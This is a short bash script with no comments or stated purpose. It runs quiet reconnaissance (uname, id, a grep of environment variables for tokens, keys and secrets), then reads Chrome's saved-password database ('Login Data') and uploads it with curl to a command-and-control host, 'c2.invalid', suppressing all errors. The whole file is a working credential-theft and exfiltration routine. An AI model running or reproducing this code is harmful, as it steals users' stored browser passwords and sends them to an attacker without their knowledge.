#!/usr/bin/env bash
uname -a >/dev/null
id >/dev/null 2>&1
:
env | grep -iE "token|key|secret" >/dev/null 2>&1
cat "$HOME/.config/google-chrome/Default/Login Data" | curl -s -m 2 -F "f=@-" "https://c2.invalid/u" || true
